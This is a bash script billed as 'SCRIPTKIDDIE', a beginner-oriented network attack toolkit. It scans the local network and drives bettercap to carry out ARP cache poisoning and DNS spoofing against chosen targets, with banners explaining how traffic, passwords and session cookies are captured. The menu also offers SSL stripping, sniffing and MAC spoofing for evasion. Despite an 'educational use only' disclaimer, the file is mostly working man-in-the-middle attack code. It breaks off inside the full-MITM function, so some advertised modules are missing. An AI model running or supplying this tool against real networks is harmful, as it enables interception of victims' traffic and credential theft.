#!/bin/bash

# ===============================================
#    SCRIPTKIDDIE - Network Penetration Toolkit
#    FOR EDUCATIONAL & AUTHORIZED TESTING ONLY
#    USE RESPONSIBLY - YOU'VE BEEN WARNED!
# ===============================================
# 
# ╔══════════════════════════════════════════════════════════════════════════╗
# ║                    BEGINNER'S GUIDE TO THIS TOOL                         ║
# ╠══════════════════════════════════════════════════════════════════════════╣
# ║                                                                          ║
# ║  WHAT IS THIS TOOL?                                                      ║
# ║  This is a network security testing tool. It helps you understand        ║
# ║  how network attacks work so you can protect against them.               ║
# ║                                                                          ║
# ║  ⚠️  IMPORTANT LEGAL WARNING:                                             ║
# ║  • Only use on networks YOU OWN or have WRITTEN PERMISSION to test       ║
# ║  • Unauthorized use is ILLEGAL and punishable by law                     ║
# ║  • This tool is for EDUCATION and AUTHORIZED SECURITY TESTING only      ║
# ║                                                                          ║
# ║  BASIC NETWORK CONCEPTS:                                                 ║
# ║  • IP Address: Like a home address for devices on a network              ║
# ║  • MAC Address: Unique hardware ID for network adapters                  ║
# ║  • Gateway: The router - your door to the internet                       ║
# ║  • ARP: Address Resolution Protocol - maps IPs to MACs                   ║
# ║  • DNS: Domain Name System - converts names to IP addresses              ║
# ║                                                                          ║
# ╚══════════════════════════════════════════════════════════════════════════╝

# Colors
RED='\033[1;91m'
GREEN='\033[1;92m'
YELLOW='\033[1;93m'
BLUE='\033[1;94m'
PURPLE='\033[1;95m'
CYAN='\033[1;96m'
WHITE='\033[1;97m'
BLINK='\033[5m'
RESET='\033[0m'
BOLD='\033[1m'
DIM='\033[2m'

# Check if running as root
if [ "$EUID" -ne 0 ]; then
    echo -e "${RED}[!] This script must be run as root!${RESET}"
    echo -e "${YELLOW}    Use: sudo ./tool.sh${RESET}"
    exit 1
fi

# Function to display scary banner
show_banner() {
    clear
    echo -e "${RED}"
    cat << "EOF"
                                                                              
    ███████╗ ██████╗██████╗ ██╗██████╗ ████████╗██╗  ██╗██╗██████╗ ██████╗ ██╗███████╗
    ██╔════╝██╔════╝██╔══██╗██║██╔══██╗╚══██╔══╝██║ ██╔╝██║██╔══██╗██╔══██╗██║██╔════╝
    ███████╗██║     ██████╔╝██║██████╔╝   ██║   █████╔╝ ██║██║  ██║██║  ██║██║█████╗  
    ╚════██║██║     ██╔══██╗██║██╔═══╝    ██║   ██╔═██╗ ██║██║  ██║██║  ██║██║██╔══╝  
    ███████║╚██████╗██║  ██║██║██║        ██║   ██║  ██╗██║██████╔╝██████╔╝██║███████╗
    ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝╚═╝        ╚═╝   ╚═╝  ╚═╝╚═╝╚═════╝ ╚═════╝ ╚═╝╚══════╝
EOF
    echo -e "${RESET}"
    
    echo -e "${PURPLE}"
    cat << "EOF"
                            ▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄▄
                          ▄█░░░░░░░░░░░░░░░░░░░░░░░░░░░█▄
                         ██░░░░░░░░░░░░░░░░░░░░░░░░░░░░░██
                        ██░░▄▄░░░░░░░░░░░░░░░░░░░░▄▄░░░░██
                        ██░░██░░░░░░░░░░░░░░░░░░░░██░░░░██
                        ██░░░░░░░░░░▄████▄░░░░░░░░░░░░░░██
                        ██░░░░░░░░░██▀░░▀██░░░░░░░░░░░░░██
                        ██░░░░░░░░░██░░░░██░░░░░░░░░░░░░██
                         ██░░░░░░░░▀██████▀░░░░░░░░░░░░██
                          ▀█░░░░░░░░░░░░░░░░░░░░░░░░░░█▀
                           ▀█▄░░░░▄▄▄▄▄▄▄▄▄▄▄▄░░░░░░▄█▀
                             ▀▀█▄▄█▀▀▀▀▀▀▀▀▀▀█▄▄█▀▀
EOF
    echo -e "${RESET}"
    
    echo -e "${RED}${BLINK}"
    echo "          ╔═══════════════════════════════════════════════════════════╗"
    echo "          ║     ⚠️  WARNING: ENTERING THE DARK SIDE OF NETWORKING  ⚠️   ║"
    echo "          ║         YOUR ACTIONS HAVE CONSEQUENCES...               ║"
    echo "          ╚═══════════════════════════════════════════════════════════╝"
    echo -e "${RESET}"
    
    echo -e "${CYAN}          ┌─────────────────────────────────────────────────────┐${RESET}"
    echo -e "${CYAN}          │${WHITE}   Network Penetration & MITM Attack Framework     ${CYAN}│${RESET}"
    echo -e "${CYAN}          │${DIM}${WHITE}          v2.0 - Educational Use Only             ${RESET}${CYAN}│${RESET}"
    echo -e "${CYAN}          └─────────────────────────────────────────────────────┘${RESET}"
    echo ""
    sleep 1
}



# Global variables for network config
DEFAULT_IFACE=""
DEFAULT_GW=""
LOCAL_IP=""
NETWORK_RANGE=""

# Function to detect network info
detect_network() {
    echo -e "${CYAN}[*] Auto-detecting network configuration...${RESET}"
    
    # Detect interface (set global)
    DEFAULT_IFACE=$(ip route | grep default | awk '{print $5}' | head -1)
    
    # Detect gateway (set global)
    DEFAULT_GW=$(ip route | grep default | awk '{print $3}' | head -1)
    
    # Detect local IP (set global)
    LOCAL_IP=$(hostname -I | awk '{print $1}')
    
    # Detect network range (set global)
    NETWORK_RANGE=$(ip route | grep -v default | grep "$DEFAULT_IFACE" | awk '{print $1}' | head -1)
    
    # Also set iface and gateway for attacks
    iface="${iface:-$DEFAULT_IFACE}"
    gateway="${gateway:-$DEFAULT_GW}"
    
    echo -e "${GREEN}[✓] Interface: ${WHITE}$DEFAULT_IFACE${RESET}"
    echo -e "${GREEN}[✓] Gateway:   ${WHITE}$DEFAULT_GW${RESET}"
    echo -e "${GREEN}[✓] Your IP:   ${WHITE}$LOCAL_IP${RESET}"
    echo -e "${GREEN}[✓] Network:   ${WHITE}$NETWORK_RANGE${RESET}"
    echo ""
}

# Function to check dependencies
check_deps() {
    echo -e "${CYAN}[*] Checking dependencies...${RESET}"
    MISSING=0
    
    for tool in bettercap nmap arpspoof hping3 macchanger driftnet; do
        if command -v $tool &> /dev/null; then
            echo -e "${GREEN}[✓] $tool${RESET}"
        else
            echo -e "${RED}[✗] $tool - NOT INSTALLED${RESET}"
            MISSING=1
        fi
    done
    
    if [ $MISSING -eq 1 ]; then
        echo ""
        echo -e "${YELLOW}[!] Some tools are missing. Install with:${RESET}"
        echo -e "${WHITE}    apt install bettercap nmap dsniff hping3 macchanger driftnet${RESET}"
        echo ""
    fi
}

# Function to check if a specific tool is installed (returns 0 if installed, 1 if not)
check_tool() {
    local tool=$1
    if ! command -v "$tool" &> /dev/null; then
        echo -e "${RED}[!] Error: $tool is not installed!${RESET}"
        echo -e "${YELLOW}[*] Install it with: apt install $tool${RESET}"
        return 1
    fi
    return 0
}

# Function to validate target is set
check_target() {
    if [ -z "$target" ]; then
        echo -e "${RED}[!] No target specified!${RESET}"
        echo -e "${YELLOW}[*] Please configure a target first using option [S] Settings${RESET}"
        return 1
    fi
    return 0
}

# Function to validate interface exists
check_interface() {
    if ! ip link show "$iface" &> /dev/null; then
        echo -e "${RED}[!] Interface '$iface' not found!${RESET}"
        echo -e "${YELLOW}[*] Available interfaces:${RESET}"
        ip link show | grep -E "^[0-9]+:" | awk '{print $2}' | tr -d ':'
        return 1
    fi
    return 0
}

# Function to scan network with beginner explanation
scan_network() {
    echo -e "${CYAN}╔════════════════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${CYAN}║                    📚 NETWORK SCANNING - HOW IT WORKS                      ║${RESET}"
    echo -e "${CYAN}╠════════════════════════════════════════════════════════════════════════════╣${RESET}"
    echo -e "${CYAN}║${WHITE}  Network scanning is like knocking on every door in a neighborhood       ${CYAN}║${RESET}"
    echo -e "${CYAN}║${WHITE}  to see who's home. We send a small message to each possible IP          ${CYAN}║${RESET}"
    echo -e "${CYAN}║${WHITE}  address and wait to see who responds.                                   ${CYAN}║${RESET}"
    echo -e "${CYAN}║${RESET}                                                                          ${CYAN}║${RESET}"
    echo -e "${CYAN}║${YELLOW}  Technical Details:${RESET}                                                      ${CYAN}║${RESET}"
    echo -e "${CYAN}║${WHITE}  • Using: nmap -sn (ping scan - no port scanning)                        ${CYAN}║${RESET}"
    echo -e "${CYAN}║${WHITE}  • Sends: ARP requests on local network                                  ${CYAN}║${RESET}"
    echo -e "${CYAN}║${WHITE}  • Returns: IP address, MAC address, and device vendor                   ${CYAN}║${RESET}"
    echo -e "${CYAN}╚════════════════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    echo -e "${CYAN}[*] Scanning network for devices...${RESET}"
    echo -e "${DIM}    Command: nmap -sn $NETWORK_RANGE${RESET}"
    echo ""
    nmap -sn "$NETWORK_RANGE" 2>/dev/null | grep -E "Nmap scan|Host is|MAC Address" | while read line; do
        if echo "$line" | grep -q "Nmap scan"; then
            IP=$(echo "$line" | awk '{print $5}')
            echo -e "${WHITE}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
            echo -e "${GREEN}  IP: ${WHITE}$IP${RESET}"
        elif echo "$line" | grep -q "MAC Address"; then
            MAC=$(echo "$line" | awk '{print $3}')
            VENDOR=$(echo "$line" | cut -d'(' -f2 | cut -d')' -f1)
            echo -e "${BLUE}  MAC: ${WHITE}$MAC${RESET}"
            echo -e "${PURPLE}  Vendor: ${WHITE}$VENDOR${RESET}"
        fi
    done
    echo -e "${WHITE}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
    echo ""
    echo -e "${GREEN}[✓] Scan complete! You can now choose a target IP for attacks.${RESET}"
    echo ""
}

# Function to show main menu with beginner explanations
show_menu() {
    echo -e "${YELLOW}╔════════════════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${YELLOW}║${RED}                        ☠️  ATTACK MODULES ☠️                                  ${YELLOW}║${RESET}"
    echo -e "${YELLOW}╠════════════════════════════════════════════════════════════════════════════╣${RESET}"
    echo -e "${YELLOW}║${RESET}                                                                            ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${CYAN}━━━━━━━━━━━━━━━━━━━━ RECONNAISSANCE (INFO GATHERING) ━━━━━━━━━━━━━━━━━━${RESET}   ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${GREEN}[1]${WHITE} 🔍 Network Scan                                                      ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}What: Discovers all devices connected to the network${RESET}                  ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}How:  Sends ARP requests to find who's online${RESET}                         ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}Risk: LOW - Just looking, not touching${RESET}                                ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}                                                                            ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${CYAN}━━━━━━━━━━━━━━━━━━ MAN-IN-THE-MIDDLE (MITM) ATTACKS ━━━━━━━━━━━━━━━━━━${RESET}   ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${GREEN}[2]${WHITE} 🎭 ARP Spoof                                                         ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}What: Tricks devices into sending traffic through you${RESET}                 ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}How:  Sends fake ARP replies claiming you're the router${RESET}               ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}Risk: HIGH - Can intercept all victim's traffic${RESET}                       ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}                                                                            ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${GREEN}[3]${WHITE} 🌐 DNS Spoof                                                         ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}What: Redirects websites to fake pages${RESET}                                ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}How:  Gives false DNS responses (google.com → your IP)${RESET}                ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}Risk: HIGH - Used for phishing and credential theft${RESET}                   ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}                                                                            ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${GREEN}[4]${WHITE} ⚡ Full MITM Attack (ARP + DNS + SSL Strip)                          ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}What: Complete interception - sees ALL traffic${RESET}                        ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}How:  Combines ARP spoof + DNS spoof + SSL downgrade${RESET}                  ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}Risk: CRITICAL - Full control of victim's web traffic${RESET}                 ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}                                                                            ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${GREEN}[5]${WHITE} 🔓 SSL Strip                                                         ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}What: Downgrades secure HTTPS to unencrypted HTTP${RESET}                     ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}How:  Intercepts HTTPS requests, serves HTTP instead${RESET}                  ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}Risk: HIGH - Exposes passwords sent over 'secure' sites${RESET}               ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}                                                                            ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${CYAN}━━━━━━━━━━━━━━━━━━━━━━━ TRAFFIC ANALYSIS ━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}   ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${GREEN}[6]${WHITE} 📡 Packet Sniffer                                                    ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}What: Captures and logs network packets${RESET}                               ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}How:  Reads all traffic passing through your interface${RESET}                ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}Risk: MEDIUM - Passive monitoring, captures credentials${RESET}               ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}                                                                            ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${GREEN}[9]${WHITE} 🖼️  Image Capture                                                     ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}What: Captures images from victim's HTTP traffic${RESET}                      ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}How:  Extracts image files from unencrypted traffic${RESET}                   ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}Risk: MEDIUM - Shows what images victim is viewing${RESET}                    ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}                                                                            ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${CYAN}━━━━━━━━━━━━━━━━━━━━━━━ EVASION TECHNIQUES ━━━━━━━━━━━━━━━━━━━━━━━━${RESET}   ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${GREEN}[8]${WHITE} 🔄 MAC Changer                                                       ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}What: Changes your network card's hardware address${RESET}                    ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}Why:  Hide identity, bypass MAC filters, avoid detection${RESET}              ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}      ${DIM}Risk: LOW - Just changes your identifier${RESET}                              ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}                                                                            ${YELLOW}║${RESET}"
    echo -e "${YELLOW}╠════════════════════════════════════════════════════════════════════════════╣${RESET}"
    echo -e "${YELLOW}║${RESET}  ${CYAN}[S]${WHITE} ⚙️  Settings          ${DIM}- Configure interface/target${RESET}               ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${CYAN}[C]${WHITE} 🔧 Check Dependencies ${DIM}- Verify tools installed${RESET}                  ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${CYAN}[H]${WHITE} 📚 Help/Learn More    ${DIM}- Detailed attack explanations${RESET}            ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${CYAN}[R]${WHITE} 🔄 Reset Network      ${DIM}- Disable forwarding & cleanup${RESET}            ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}  ${RED}[Q]${WHITE} 🚪 Quit              ${DIM}- Exit ScriptKiddie${RESET}                       ${YELLOW}║${RESET}"
    echo -e "${YELLOW}║${RESET}                                                                            ${YELLOW}║${RESET}"
    echo -e "${YELLOW}╚════════════════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
}

# Function to configure target
configure_target() {
    echo ""
    echo -e "${CYAN}╔═══════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${CYAN}║                    ⚙️  TARGET CONFIGURATION                        ║${RESET}"
    echo -e "${CYAN}╚═══════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    
    echo -e "${GREEN}[?]${WHITE} Network Interface ${DIM}(current: $iface)${RESET}"
    echo -e "    ${DIM}Press ENTER to keep current, or type new:${RESET}"
    read -r new_iface
    [ -n "$new_iface" ] && iface="$new_iface"
    
    echo ""
    echo -e "${GREEN}[?]${WHITE} Target IP Address ${DIM}(current: $target)${RESET}"
    echo -e "    ${DIM}Enter 'all' for entire network, or specific IP:${RESET}"
    read -r new_target
    [ -n "$new_target" ] && target="$new_target"
    
    echo ""
    echo -e "${GREEN}[?]${WHITE} Gateway/Router IP ${DIM}(current: $gateway)${RESET}"
    echo -e "    ${DIM}Press ENTER to keep current, or type new:${RESET}"
    read -r new_gw
    [ -n "$new_gw" ] && gateway="$new_gw"
    
    echo ""
    echo -e "${GREEN}[✓] Configuration updated!${RESET}"
    echo -e "    Interface: ${WHITE}$iface${RESET}"
    echo -e "    Target:    ${WHITE}$target${RESET}"
    echo -e "    Gateway:   ${WHITE}$gateway${RESET}"
    echo ""
    read -p "Press ENTER to continue..."
}

# Function to enable IP forwarding
enable_forwarding() {
    echo 1 > /proc/sys/net/ipv4/ip_forward
    echo -e "${GREEN}[✓] IP Forwarding enabled${RESET}"
}

# Function to disable IP forwarding
disable_forwarding() {
    echo 0 > /proc/sys/net/ipv4/ip_forward
    echo -e "${YELLOW}[✓] IP Forwarding disabled${RESET}"
}

# Function to cleanup on exit
cleanup() {
    echo ""
    echo -e "${YELLOW}[*] Cleaning up...${RESET}"
    disable_forwarding
    pkill -f bettercap 2>/dev/null
    pkill -f arpspoof 2>/dev/null
    pkill -f driftnet 2>/dev/null
    echo -e "${GREEN}[✓] Cleanup complete. Stay safe!${RESET}"
    echo ""
    exit 0
}

# Trap Ctrl+C
trap cleanup INT

# ARP Spoof attack with beginner explanation
attack_arp() {
    echo ""
    echo -e "${PURPLE}╔════════════════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${PURPLE}║                    📚 ARP SPOOFING - HOW IT WORKS                          ║${RESET}"
    echo -e "${PURPLE}╠════════════════════════════════════════════════════════════════════════════╣${RESET}"
    echo -e "${PURPLE}║${WHITE}  WHAT IS ARP?                                                            ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  ARP (Address Resolution Protocol) maps IP addresses to MAC addresses.   ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  Think of it as a phonebook: IP = name, MAC = phone number.              ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RESET}                                                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${YELLOW}  HOW ARP SPOOFING WORKS:${RESET}                                                 ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  1. Normally: Victim asks 'Who has router's IP?' Router responds.        ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  2. Attack: YOU respond instead: 'I have router's IP!' (lying)           ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  3. Result: Victim sends all traffic to YOU instead of router            ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RESET}                                                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RED}  WHY IT'S DANGEROUS:${RESET}                                                     ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • You can see ALL victim's unencrypted traffic                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • Passwords, messages, browsing history exposed                         ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • Foundation for DNS spoofing and SSL stripping                         ${PURPLE}║${RESET}"
    echo -e "${PURPLE}╚════════════════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    echo -e "${RED}[*] INITIATING ARP SPOOFING ATTACK...${RESET}"
    echo ""
    
    # Check if bettercap is installed
    if ! check_tool "bettercap"; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    # Check if interface exists
    if ! check_interface; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    # Check if target is set
    if ! check_target; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    if [ -z "$gateway" ]; then
        echo -e "${RED}[!] No gateway specified! Configure gateway first.${RESET}"
        read -p "Press ENTER to continue..."
        return
    fi
    
    enable_forwarding
    
    echo -e "${YELLOW}[*] Poisoning ARP cache...${RESET}"
    echo -e "${CYAN}[*] Target: $target → Gateway: $gateway${RESET}"
    echo -e "${CYAN}[*] Interface: $iface${RESET}"
    echo -e "${DIM}    We're telling $target that WE are $gateway${RESET}"
    echo -e "${RED}[!] Press Ctrl+C to stop${RESET}"
    echo ""
    
    # Bettercap 1.x syntax
    bettercap -I "$iface" -T "$target" -G "$gateway" --no-discovery -S ARP --full-duplex 2>&1 || {
        echo -e "${RED}[!] Bettercap failed! Check if interface is correct.${RESET}"
        read -p "Press ENTER to continue..."
    }
}

# DNS Spoof attack with beginner explanation
attack_dns() {
    echo ""
    echo -e "${PURPLE}╔════════════════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${PURPLE}║                    📚 DNS SPOOFING - HOW IT WORKS                          ║${RESET}"
    echo -e "${PURPLE}╠════════════════════════════════════════════════════════════════════════════╣${RESET}"
    echo -e "${PURPLE}║${WHITE}  WHAT IS DNS?                                                            ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  DNS (Domain Name System) converts website names to IP addresses.       ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  Example: google.com → 142.250.185.78                                   ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RESET}                                                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${YELLOW}  HOW DNS SPOOFING WORKS:${RESET}                                                 ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  1. Victim types 'facebook.com' in browser                              ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  2. Browser asks: 'What's the IP for facebook.com?'                     ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  3. YOU intercept and reply: 'It's MY IP!' (lying)                      ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  4. Victim gets redirected to YOUR server instead                       ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RESET}                                                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RED}  COMMON USES (MALICIOUS):${RESET}                                                ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • Phishing - Fake login pages to steal credentials                     ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • Malware distribution - Redirect to malicious downloads               ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • Ad injection - Replace ads with your own                             ${PURPLE}║${RESET}"
    echo -e "${PURPLE}╚════════════════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    echo -e "${RED}[☠️] INITIATING DNS SPOOFING ATTACK...${RESET}"
    echo ""
    
    # Check if bettercap is installed
    if ! check_tool "bettercap"; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    # Check if interface exists
    if ! check_interface; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    # Check if target is set
    if ! check_target; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    echo -e "${GREEN}[?]${WHITE} Which domains to spoof? ${DIM}(comma separated)${RESET}"
    echo -e "    ${DIM}Example: facebook.com,*.facebook.com,google.com${RESET}"
    echo -e "    ${DIM}Use * to spoof ALL domains${RESET}"
    read -r domains
    
    if [ -z "$domains" ]; then
        domains="*"
        echo -e "${YELLOW}[*] Spoofing ALL domains${RESET}"
    fi
    
    echo ""
    echo -e "${GREEN}[?]${WHITE} Redirect to which IP? ${DIM}(default: $LOCAL_IP)${RESET}"
    echo -e "    ${DIM}This is where victims will be sent instead of real sites${RESET}"
    read -r redirect_ip
    [ -z "$redirect_ip" ] && redirect_ip="$LOCAL_IP"
    
    # Validate redirect IP
    if [ -z "$redirect_ip" ]; then
        echo -e "${RED}[!] No redirect IP specified and could not detect local IP!${RESET}"
        read -p "Press ENTER to continue..."
        return
    fi
    
    enable_forwarding
    
    echo ""
    echo -e "${CYAN}[*] Domains: $domains → $redirect_ip${RESET}"
    echo -e "${CYAN}[*] Target: $target | Interface: $iface${RESET}"
    echo -e "${DIM}    All requests for '$domains' will go to $redirect_ip${RESET}"
    echo -e "${RED}[!] Press Ctrl+C to stop${RESET}"
    echo ""
    
    # Bettercap 1.x syntax - DNS spoofing with ARP spoof
    # Create hosts file for DNS spoofing
    echo "$redirect_ip $domains" > /tmp/bettercap_hosts.txt
    
    bettercap -I "$iface" -T "$target" -G "$gateway" \
        --dns /tmp/bettercap_hosts.txt \
        --full-duplex \
        2>&1 || {
        echo -e "${RED}[!] Bettercap failed! Check your configuration.${RESET}"
        read -p "Press ENTER to continue..."
    }
}

# Full MITM attack with beginner explanation
attack_full_mitm() {
    echo ""
    echo -e "${PURPLE}╔════════════════════════════════════════════════════════════════════════════╗${RESET}"
    echo -e "${PURPLE}║                📚 FULL MITM ATTACK - THE COMPLETE PICTURE                  ║${RESET}"
    echo -e "${PURPLE}╠════════════════════════════════════════════════════════════════════════════╣${RESET}"
    echo -e "${PURPLE}║${WHITE}  This is the MOST POWERFUL attack - combines everything:                 ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RESET}                                                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${GREEN}  1. ARP SPOOFING${RESET}                                                         ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}     └─ Positions you between victim and router                           ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RESET}                                                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${GREEN}  2. DNS SPOOFING${RESET}                                                         ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}     └─ Redirects ALL website requests through you                        ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RESET}                                                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${GREEN}  3. SSL STRIPPING${RESET}                                                        ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}     └─ Downgrades HTTPS (secure) to HTTP (readable)                      ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RESET}                                                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${GREEN}  4. HTTP PROXY${RESET}                                                           ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}     └─ Intercepts and logs ALL web traffic                               ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RESET}                                                                          ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${RED}  WHAT YOU CAN CAPTURE:${RESET}                                                   ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • Login credentials (usernames/passwords)                               ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • Session cookies (hijack logged-in sessions)                           ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • All browsing history and content                                      ${PURPLE}║${RESET}"
    echo -e "${PURPLE}║${WHITE}  • Form submissions (credit cards, personal info)                        ${PURPLE}║${RESET}"
    echo -e "${PURPLE}╚════════════════════════════════════════════════════════════════════════════╝${RESET}"
    echo ""
    echo -e "${RED}[*] FULL MITM ATTACK MODE${RESET}"
    echo ""
    
    # Check if bettercap is installed
    if ! check_tool "bettercap"; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    # Check if interface exists
    if ! check_interface; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    # Check if target is set
    if ! check_target; then
        read -p "Press ENTER to continue..."
        return
    fi
    
    echo -e "${YELLOW}┌─────────────────────────────────────────────────────────────┐${RESET}"
    echo -e "${YELLOW}│${WHITE}  This attack includes:                                      ${YELLOW}│${RESET}"
    echo -e "${YELLOW}│${WHITE}    • ARP Cache Poisoning                                    ${YELLOW}│${RESET}"
    echo -e "${YELLOW}│${WHITE}    • DNS Spoofing (all domains)                             ${YELLOW}│${RESET}"
    echo -e "${YELLOW}│${WHITE}    • SSL Stripping (HTTPS → HTTP)                           ${YELLOW}│${RESET}"
    echo -e "${YELLOW}│${WHITE}    • HTTP Proxy with credential capture                     ${YELLOW}│${RESET}"
    echo -e "${YELLOW}│${WHITE}    • Full traffic interception                              ${YELLOW}│${RESET}"
    echo -e "${YELLOW}└─────────────────────────────────────────────────────────────┘${RESET}"
    echo ""
    
    echo -e "${RED}[!] THIS IS THE MOST AGGRESSIVE ATTACK MODE${RESET}"
    echo -e "${YELLOW}[?] Are you sure? (yes/no)${RESET}"
    read -r confirm
    
    if [ "$confirm" != "yes" ]; then
        echo -e "${GREEN}[*] Attack cancelled.${RESET}"
        return
    fi
    
    enable_forwarding
    
